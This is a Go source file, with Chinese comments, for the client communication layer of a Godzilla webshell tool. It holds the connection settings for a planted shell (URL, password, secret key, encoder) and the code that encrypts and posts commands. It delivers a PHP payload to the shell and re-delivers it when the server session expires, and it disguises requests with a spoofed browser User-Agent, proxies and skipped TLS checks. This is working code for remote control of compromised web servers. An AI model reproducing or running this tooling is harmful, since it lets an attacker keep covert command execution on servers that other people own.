// Package client 是哥斯拉客户端（“监听器”的通信层）：负责 HTTP 会话 + 编解码 + 参数封装。
package client

import (
	"bytes"
	"crypto/tls"
	"errors"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/cookiejar"
	"net/url"
	"strings"
	"sync"
	"time"

	"xuantong/webshelllistener/engines/godzilla/codec"
	"xuantong/webshelllistener/engines/godzilla/param"
)

// Config 一条 Shell 连接的全部参数（对应 ShellEntity）。
type Config struct {
	URL       string            // 马地址
	Pass      string            // 密码
	SecretKey string            // 密钥
	Codec     string            // 加密器注册名，如 PHP_XOR_BASE64
	Encoding  string            // 字符集，默认 UTF-8
	Headers   map[string]string // 附加请求头
	ReqLeft   string            // 请求前缀（reqLeft）
	ReqRight  string            // 请求后缀（reqRight）
	UserAgent string
	Timeout   time.Duration
	Proxy     string // 支持 http:// / socks5://
	Insecure  bool   // 跳过 TLS 校验
	// Gzip 为 true 时请求体在加密前先 gzip。
	// Java/C# 的 payload 用 GZIPInputStream 读参数，**必须**开启。
	Gzip bool
}

// Client 一个可复用的会话。
type Client struct {
	cfg     Config
	codec   codec.Codec
	hc      *http.Client
	mu      sync.Mutex
	booted  bool
	payload []byte
}

// New 构造客户端。
func New(cfg Config) (*Client, error) {
	if cfg.URL == "" {
		return nil, errors.New("url 不能为空")
	}
	if cfg.Encoding == "" {
		cfg.Encoding = "UTF-8"
	}
	if cfg.Timeout <= 0 {
		cfg.Timeout = 20 * time.Second
	}
	cdc, err := codec.New(cfg.Codec, cfg.Pass, cfg.SecretKey)
	if err != nil {
		return nil, err
	}
	jar, _ := cookiejar.New(nil)
	tr := &http.Transport{
		TLSClientConfig:     &tls.Config{InsecureSkipVerify: cfg.Insecure},
		MaxIdleConns:        4,
		IdleConnTimeout:     90 * time.Second,
		DisableCompression:  true, // 自己处理 Content-Encoding，避免和马的应用层 gzip 打架
		TLSHandshakeTimeout: 10 * time.Second,
	}
	if cfg.Proxy != "" {
		pu, err := url.Parse(cfg.Proxy)
		if err != nil {
			return nil, fmt.Errorf("proxy 解析失败: %w", err)
		}
		tr.Proxy = http.ProxyURL(pu)
	}
	return &Client{cfg: cfg, codec: cdc, hc: &http.Client{Jar: jar, Transport: tr, Timeout: cfg.Timeout}}, nil
}

// HTTPStatusError 表示服务端返回了 4xx/5xx。
type HTTPStatusError struct {
	Code int
	Body string
}

func (e *HTTPStatusError) Error() string {
	return fmt.Sprintf("HTTP %d: %s", e.Code, e.Body)
}

// URL 返回马地址。
func (c *Client) URL() string { return c.cfg.URL }

// SetPayload 设置首包要下发的 payload（一般是 payload.php 全文）。
func (c *Client) SetPayload(p []byte) { c.payload = p }

// Bootstrap 下发 payload。真实 PHP 马收到后会存进 session 并不回包，
// 因此这里允许无标记（错误响应也视为成功），只要 HTTP 层没炸。
func (c *Client) Bootstrap() error {
	if len(c.payload) == 0 {
		return errors.New("payload 为空")
	}
	c.mu.Lock()
	defer c.mu.Unlock()
	_, err := c.send(c.payload, true, false)
	if err != nil {
		return fmt.Errorf("payload 下发失败: %w", err)
	}
	c.booted = true
	return nil
}

// ResetSession 丢弃 cookie 与 bootstrap 状态，下次请求会重新建立会话。
//
// 关闭会话（close/closeEx）后必须调用：ASP 的 Session.Abandon() 会让旧
// ASPSESSIONID 失效，继续带着那个 cookie 发请求，IIS 会一直返回 500。
func (c *Client) ResetSession() {
	c.mu.Lock()
	c.booted = false
	c.mu.Unlock()
	jar, _ := cookiejar.New(nil)
	c.hc.Jar = jar
}

// Call 调用马上的一个函数（methodName + 参数）。
//
// 内置会话自愈：PHP 马的 payload 存在 session 里，session 过期后服务端会回
// "function xxx not exist"，此时自动重投一次 payload 再重试。
func (c *Client) Call(method string, args map[string][]byte) ([]byte, error) {
	m := make(map[string][]byte, len(args)+1)
	for k, v := range args {
		m[k] = v
	}
	m["methodName"] = []byte(method)

	c.mu.Lock()
	defer c.mu.Unlock()

	if !c.booted && len(c.payload) > 0 {
		if _, err := c.send(c.payload, true, false); err == nil {
			c.booted = true
		}
	}

	out, err := c.send(param.Marshal(m), false, c.cfg.Gzip)
	// 会话丢失时 PHP 马会返回空响应（连左右标记都没有），据此判断需要重投 payload
	if errors.Is(err, codec.ErrTruncated) {
		return nil, err // 马端自己挂了，重投 payload 也没用
	}
	lost := errors.Is(err, codec.ErrMarkerNotFound) || needsRebootstrap(out, method) || serverBroken(err)
	if len(c.payload) == 0 || !lost {
		return out, err
	}
	if _, e := c.send(c.payload, true, false); e != nil {
		return out, err
	}
	return c.send(param.Marshal(m), false, c.cfg.Gzip)
}

// serverBroken：JSP 马在 session 丢失后会把参数当类去 defineClass，
// 抛 ClassFormatError（属 Error 非 Exception，JSP 里的 catch 接不住）→ 500。
// 因此 5xx 也视为会话丢失，重投 payload 再试。
func serverBroken(err error) bool {
	var hs *HTTPStatusError
	return errors.As(err, &hs) && hs.Code >= 500
}

// needsRebootstrap 精确判断服务端是否丢了 payload（避免把命令输出误判）。
func needsRebootstrap(out []byte, method string) bool {
	s := strings.TrimSpace(string(out))
	return s == "function "+method+" not exist" ||
		s == "methodName Is Null" ||
		strings.HasSuffix(s, " no load")
}

// Raw 发送一段自定义明文参数流（高级用法）。
func (c *Client) Raw(plain []byte) ([]byte, error) {
	c.mu.Lock()
	defer c.mu.Unlock()
	return c.send(plain, false, c.cfg.Gzip)
}

// send 完成 加密 → 包裹 → POST → 解包 → 解密（→ 解 gzip）。
func (c *Client) send(plain []byte, quiet, gz bool) ([]byte, error) {
	if gz {
		packed, err := gzipBytes(plain)
		if err != nil {
			return nil, err
		}
		plain = packed
	}
	body, err := c.codec.Encode(plain)
	if err != nil {
		return nil, err
	}
	if c.codec.Wraps() {
		full := make([]byte, 0, len(c.cfg.ReqLeft)+len(body)+len(c.cfg.ReqRight))
		full = append(full, c.cfg.ReqLeft...)
		full = append(full, body...)
		full = append(full, c.cfg.ReqRight...)
		body = full
	}

	req, err := http.NewRequest(http.MethodPost, c.cfg.URL, bytes.NewReader(body))
	if err != nil {
		return nil, err
	}
	if ct, ok := c.codec.(codec.ContentTyper); ok {
		if v := ct.ContentType(); v != "" {
			req.Header.Set("Content-Type", v)
		}
	}
	if c.cfg.UserAgent != "" {
		req.Header.Set("User-Agent", c.cfg.UserAgent)
	} else {
		req.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36")
	}
	if hp, ok := c.codec.(codec.HeaderProvider); ok {
		for k, v := range hp.Headers() {
			req.Header.Set(k, v)
		}
	}
	for k, v := range c.cfg.Headers {
		req.Header.Set(k, v)
	}

	resp, err := c.hc.Do(req)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()
	raw, err := io.ReadAll(resp.Body)
	if err != nil {
		return nil, err
	}
	if resp.StatusCode >= 400 && !quiet {
		return nil, &HTTPStatusError{Code: resp.StatusCode, Body: snippet(raw, 400)}
	}

	out, err := c.codec.Decode(raw)
	if err != nil {
		if quiet {
			return nil, nil // 首包无回显是正常的
		}
		return nil, fmt.Errorf("%w（响应前 400 字节: %s）", err, snippet(raw, 400))
	}
	return maybeGunzip(out), nil
}

// maybeGunzip 哥斯拉的应用层 gzip：明文以 1F 8B 开头则解压。
func maybeGunzip(b []byte) []byte {
	if len(b) >= 2 && b[0] == 0x1F && b[1] == 0x8B {
		if out, err := gunzip(b); err == nil {
			return out
		}
	}
	return b
}

func snippet(b []byte, n int) string {
	s := strings.TrimSpace(string(b))
	if len(s) > n {
		s = s[:n] + "..."
	}
	return strings.ReplaceAll(s, "\n", " ")
}

// DialCheck 仅做 TCP 连通性检查。
func DialCheck(addr string, timeout time.Duration) error {
	conn, err := net.DialTimeout("tcp", addr, timeout)
	if err != nil {
		return err
	}
	return conn.Close()
}
